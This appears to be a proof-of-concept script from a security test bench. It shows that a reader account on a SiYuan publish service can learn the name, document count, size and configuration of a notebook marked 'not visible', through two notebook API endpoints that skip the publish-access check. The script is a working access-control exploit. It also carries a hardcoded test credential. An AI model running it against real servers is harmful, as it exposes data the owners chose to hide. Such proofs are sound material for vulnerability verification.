#!/usr/bin/env python3
"""SiYuan v3.7.4-alpha.1 publish service: a reader learns the name and metadata of a notebook
whose publish access is 'not visible', via /api/notebook/getNotebookInfo and /api/notebook/getNotebookConf.
usage: python3 -I proof.py http://127.0.0.1:6808 [hidden-notebook-id]
The reader account and the two notebooks are made by the bench's setup_site.py when the server is built.
A reader cannot create notebooks, and the owner port needs an access code, so this script does not create them.
The hidden id is read from /tmp/hidden-notebook-id.txt, the id that leaked."""
import base64, json, sys, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:6808").rstrip("/")
AUTH = "Basic " + base64.b64encode(b"reader:Local-test-only-0001!").decode()

def post(path, body, auth=True):
    h = {"Content-Type": "application/json"}
    if auth:
        h["Authorization"] = AUTH
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(), headers=h)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            raw = r.read()
            return r.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        return e.code, None

def fail(msg):
    print("FAIL:", msg); print("PROOF: FAILED"); sys.exit(1)

try:
    hid = sys.argv[2] if len(sys.argv) > 2 else open("/tmp/hidden-notebook-id.txt").read().strip()
except OSError:
    fail("no hidden notebook id (pass as argv[2] or /tmp/hidden-notebook-id.txt)")

# Control 0: without a sign-in, the service refuses.
st, _ = post("/api/notebook/lsNotebooks", {}, auth=False)
if st != 401:
    fail("unauthenticated request was not refused (status %s)" % st)
print("control: unauthenticated -> HTTP 401")

# Control 1: the reader's notebook list hides the notebook.
st, j = post("/api/notebook/lsNotebooks", {})
if st != 200 or not j or j.get("code") != 0:
    fail("lsNotebooks as reader failed: %s %s" % (st, j))
nbs = j["data"]["notebooks"]
visible_ids = {n["id"] for n in nbs}
visible_names = {n["name"] for n in nbs}
if not nbs:
    fail("reader sees no notebooks; workspace not set up?")
if hid in visible_ids:
    fail("hidden notebook is listed to readers; setup does not match")
print("control: lsNotebooks as reader shows only", sorted(visible_names), "- hidden id not listed")

# Control 2: the reader gets no document list for the notebook.
st, j = post("/api/filetree/listDocsByPath", {"notebook": hid, "path": "/"})
if st == 200 and j and j.get("code") == 0 and j["data"].get("files"):
    fail("listDocsByPath already exposes the hidden notebook's files; control does not hold")
print("control: listDocsByPath on hidden notebook -> no files")

# Gap: getNotebookInfo (route has CheckAuth only, no publish-access check) returns name + metadata.
leaked = []
st, j = post("/api/notebook/getNotebookInfo", {"notebook": hid})
if st == 200 and j and j.get("code") == 0:
    info = j["data"]["boxInfo"]
    if info.get("id") == hid and info.get("name") and info["name"] not in visible_names:
        print("GAP getNotebookInfo: name=%r docCount=%s size=%s mtime=%s" % (info["name"], info.get("docCount"), info.get("size"), info.get("hMtime")))
        leaked.append(info["name"])
# Same gap in getNotebookConf: only key material is hidden for non-admins, not the name.
st, j = post("/api/notebook/getNotebookConf", {"notebook": hid})
if st == 200 and j and j.get("code") == 0:
    d = j["data"]
    if d.get("box") == hid and d.get("name") and d["name"] not in visible_names:
        print("GAP getNotebookConf: name=%r conf=%s" % (d["name"], json.dumps(d.get("conf"))[:200]))
        leaked.append(d["name"])

if not leaked:
    fail("hidden notebook name not exposed")
print("PROOF: OK")
sys.exit(0)
